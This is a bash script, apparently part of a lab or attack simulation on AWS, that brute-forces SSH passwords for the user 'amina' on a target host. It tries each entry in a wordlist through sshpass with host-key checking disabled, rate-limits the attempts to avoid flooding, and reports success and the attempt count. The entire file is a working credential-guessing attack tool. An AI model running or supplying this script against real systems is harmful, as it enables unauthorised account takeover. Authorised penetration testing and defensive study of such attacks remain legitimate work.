#!/usr/bin/env bash
# A2 SSH brute force, rate-limited. Args: <target> [delay_seconds].
# Tries each password in /tmp/wl.txt against user amina, waiting <delay> between tries
# (a few per minute, so it never floods: AWS forbids login request flooding).
# Prints "<success yes|no> <attempts>".
set -eu
target="$1"; delay="${2:-12}"; user=amina; n=0
# Learn the host key first, so the client will send a password to this host
mkdir -p ~/.ssh; ssh-keyscan -T5 "$target" >> ~/.ssh/known_hosts 2>/dev/null || true
while IFS= read -r pw; do
  n=$((n+1))
  if sshpass -p "$pw" ssh -o StrictHostKeyChecking=no -o PreferredAuthentications=password \
       -o PubkeyAuthentication=no -o ConnectTimeout=8 "$user@$target" true 2>/dev/null; then
    echo "yes $n"; exit 0
  fi
  sleep "$delay"
done < /tmp/wl.txt
echo "no $n"
